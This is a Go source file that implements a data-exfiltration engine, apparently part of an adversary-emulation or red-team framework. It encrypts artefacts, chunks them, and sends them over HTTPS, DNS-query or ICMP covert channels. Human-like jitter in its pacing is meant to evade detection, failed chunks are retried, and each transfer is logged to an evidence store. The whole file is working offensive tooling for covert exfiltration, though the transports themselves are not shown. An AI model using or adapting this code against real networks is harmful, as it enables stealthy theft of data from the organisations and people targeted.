package server

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"forge/agent/behavior"
)

const (
	exfilDefaultChunkSize = 4 * 1024
	exfilMaxArtefactSize  = 16 << 20
	exfilDefaultRetries   = 3
	exfilDefaultTimeout   = 10 * time.Second
	exfilDefaultInterval  = 250 * time.Millisecond
	// exfilDNSFallbackDomain is used when the caller did not supply a resolver
	// zone for DNS transfer. ".invalid" can never resolve on the public internet.
	exfilDNSFallbackDomain = "exfil.invalid"
)

// ExfilPacket is one sealed chunk on the wire. Data carries the raw sealed
// bytes for https/chunked/cloud or the encoded payload for icmp; DNSNames
// carries the query names for dns. No field ever holds plaintext.
type ExfilPacket struct {
	Channel    string   `json:"channel"`
	ArtefactID string   `json:"artefact_id"`
	KeyID      string   `json:"key_id"`
	ChunkIndex int      `json:"chunk_index"`
	ChunkTotal int      `json:"chunk_total"`
	Data       []byte   `json:"data,omitempty"`
	DNSNames   []string `json:"dns_names,omitempty"`
}

// ExfilTransport delivers one packet. The production tunnel implements it; tests
// inject a recorder so no socket is opened.
type ExfilTransport interface {
	Send(ctx context.Context, p ExfilPacket) error
}

// ExfilPacer applies a fixed minimum interval plus human-like jitter sampled
// from the shared behavior profile. Sleep is injectable so tests never wait.
type ExfilPacer struct {
	Interval time.Duration
	Jitter   *behavior.Profile
	sleep    func(context.Context, time.Duration) error
}

// NewExfilPacer builds a pacer. A nil sleep falls back to a context-aware timer.
func NewExfilPacer(interval time.Duration, jitter *behavior.Profile, sleep func(context.Context, time.Duration) error) *ExfilPacer {
	if interval < 0 {
		interval = 0
	}
	if sleep == nil {
		sleep = sleepExfil
	}
	return &ExfilPacer{Interval: interval, Jitter: jitter, sleep: sleep}
}

// Wait blocks for the next send slot and returns the applied duration.
func (p *ExfilPacer) Wait(ctx context.Context) (time.Duration, error) {
	if p == nil {
		return 0, nil
	}
	d := p.Interval
	if p.Jitter != nil {
		d += p.Jitter.Delay(behavior.Dwell)
	}
	if err := p.sleep(ctx, d); err != nil {
		return d, err
	}
	return d, nil
}

func sleepExfil(ctx context.Context, d time.Duration) error {
	if d <= 0 {
		return ctx.Err()
	}
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-t.C:
		return nil
	}
}

// ExfilEngine seals one artefact, splits it into bounded chunks, reports the
// channel choice, and lands the sealed artefact in the evidence store. It never
// returns or logs plaintext or key material.
type ExfilEngine struct {
	Key          *ExfilKey
	Channel      string
	Transport    ExfilTransport
	Pacer        *ExfilPacer
	EvidenceDir  string
	DNSDomain    string
	ChunkSize    int
	MaxRetries   int
	ChunkTimeout time.Duration
}

// ExfilResult is the non-secret record of one transfer: artefact hash, size,
// key id, channel and retry count. It is safe to put in activity metadata.
type ExfilResult struct {
	ArtefactID string `json:"artefact_id"`
	Channel    string `json:"channel"`
	KeyID      string `json:"key_id"`
	SHA256     string `json:"sha256"`
	Size       int64  `json:"size"`
	Chunks     int    `json:"chunks"`
	Retries    int    `json:"retries"`
}

// Transfer encrypts data once, sends every chunk with bounded retries and
// rate/jitter pacing, then lands the sealed artefact in EvidenceDir. A dropped
// chunk is retried up to MaxRetries times before the transfer fails.
func (e *ExfilEngine) Transfer(ctx context.Context, artefactID string, data []byte) (ExfilResult, error) {
	artefactID = strings.TrimSpace(artefactID)
	if artefactID == "" {
		return ExfilResult{}, errors.New("exfil: artefact id is required")
	}
	if e == nil {
		return ExfilResult{}, errors.New("exfil: engine is nil")
	}
	if e.Key == nil {
		return ExfilResult{}, errors.New("exfil: key is required")
	}
	if e.Transport == nil {
		return ExfilResult{}, errors.New("exfil: transport is required")
	}
	if strings.TrimSpace(e.EvidenceDir) == "" {
		return ExfilResult{}, errors.New("exfil: evidence directory is required (artefacts land in the evidence store only)")
	}
	channel := strings.ToLower(strings.TrimSpace(e.Channel))
	if !exfilChannels[channel] {
		return ExfilResult{}, fmt.Errorf("exfil: unknown channel %q", e.Channel)
	}
	if len(data) == 0 {
		return ExfilResult{}, errors.New("exfil: empty artefact")
	}
	if len(data) > exfilMaxArtefactSize {
		return ExfilResult{}, fmt.Errorf("exfil: artefact %d bytes exceeds the %d-byte bound", len(data), exfilMaxArtefactSize)
	}

	sealed, err := e.Key.Seal(data)
	if err != nil {
		return ExfilResult{}, err
	}
	sum := sha256.Sum256(sealed)
	result := ExfilResult{
		ArtefactID: artefactID,
		Channel:    channel,
		KeyID:      e.Key.ID(),
		SHA256:     hex.EncodeToString(sum[:]),
		Size:       int64(len(sealed)),
	}

	size := e.ChunkSize
	if size <= 0 {
		size = exfilDefaultChunkSize
	}
	chunks, err := SplitExfilChunks(sealed, size)
	if err != nil {
		return ExfilResult{}, err
	}
	result.Chunks = len(chunks)

	retries := e.MaxRetries
	if retries <= 0 {
		retries = exfilDefaultRetries
	}
	if retries > exfilMaxRetries {
		retries = exfilMaxRetries
	}
	timeout := e.ChunkTimeout
	if timeout <= 0 {
		timeout = exfilDefaultTimeout
	}
	pacer := e.Pacer
	if pacer == nil {
		pacer = NewExfilPacer(exfilDefaultInterval, nil, nil)
	}
	domain := e.DNSDomain
	if domain == "" {
		domain = exfilDNSFallbackDomain
	}

	for _, chunk := range chunks {
		pkt, err := e.packet(channel, artefactID, result.KeyID, domain, chunk)
		if err != nil {
			return result, err
		}
		var sendErr error
		for attempt := 0; attempt <= retries; attempt++ {
			if _, err := pacer.Wait(ctx); err != nil {
				return result, err
			}
			sendCtx, cancel := context.WithTimeout(ctx, timeout)
			sendErr = e.Transport.Send(sendCtx, pkt)
			cancel()
			if sendErr == nil {
				break
			}
			if ctx.Err() != nil {
				return result, ctx.Err()
			}
			if attempt == retries {
				return result, fmt.Errorf("exfil: chunk %d failed after %d attempts: %w", chunk.Index, retries+1, sendErr)
			}
			result.Retries++
		}
	}

	if err := landExfilArtefact(e.EvidenceDir, result, sealed); err != nil {
		return result, err
	}
	return result, nil
}

func (e *ExfilEngine) packet(channel, artefactID, keyID, domain string, chunk ExfilChunk) (ExfilPacket, error) {
	pkt := ExfilPacket{
		Channel:    channel,
		ArtefactID: artefactID,
		KeyID:      keyID,
		ChunkIndex: chunk.Index,
		ChunkTotal: chunk.Total,
	}
	switch channel {
	case ExfilChannelDNS:
		names, err := EncodeExfilDNS(chunk.Data, domain)
		if err != nil {
			return ExfilPacket{}, err
		}
		pkt.DNSNames = names
	case ExfilChannelICMP:
		data, err := EncodeExfilICMP(chunk.Data, uint16(chunk.Index))
		if err != nil {
			return ExfilPacket{}, err
		}
		pkt.Data = data
	default:
		pkt.Data = chunk.Data
	}
	return pkt, nil
}

// landExfilArtefact writes the sealed bytes under the evidence directory and
// appends a JSONL record carrying the SHA-256, key id, channel and size. The key
// itself is never written.
func landExfilArtefact(root string, result ExfilResult, sealed []byte) error {
	if len(result.SHA256) != 64 {
		return errors.New("exfil evidence: invalid artefact hash")
	}
	sum := sha256.Sum256(sealed)
	if got := hex.EncodeToString(sum[:]); got != result.SHA256 {
		return errors.New("exfil evidence: sealed artefact hash mismatch")
	}
	base := filepath.Join(root, "exfil")
	blobDir := filepath.Join(base, "blobs", result.SHA256[:2])
	if err := os.MkdirAll(blobDir, 0o700); err != nil {
		return fmt.Errorf("exfil evidence: %w", err)
	}
	path := filepath.Join(blobDir, result.SHA256+".bin")
	tmp, err := os.CreateTemp(blobDir, ".artefact-")
	if err != nil {
		return fmt.Errorf("exfil evidence: %w", err)
	}
	tmpName := tmp.Name()
	defer os.Remove(tmpName)
	if _, err := tmp.Write(sealed); err != nil {
		tmp.Close()
		return fmt.Errorf("exfil evidence: %w", err)
	}
	if err := tmp.Sync(); err != nil {
		tmp.Close()
		return fmt.Errorf("exfil evidence: %w", err)
	}
	if err := tmp.Close(); err != nil {
		return fmt.Errorf("exfil evidence: %w", err)
	}
	if err := os.Chmod(tmpName, 0o600); err != nil {
		return fmt.Errorf("exfil evidence: %w", err)
	}
	if err := os.Rename(tmpName, path); err != nil {
		return fmt.Errorf("exfil evidence: %w", err)
	}

	line, err := json.Marshal(result)
	if err != nil {
		return fmt.Errorf("exfil evidence: %w", err)
	}
	index, err := os.OpenFile(filepath.Join(base, "index.jsonl"), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600)
	if err != nil {
		return fmt.Errorf("exfil evidence: %w", err)
	}
	_, writeErr := index.Write(append(line, '\n'))
	syncErr := index.Sync()
	closeErr := index.Close()
	return errors.Join(writeErr, syncErr, closeErr)
}
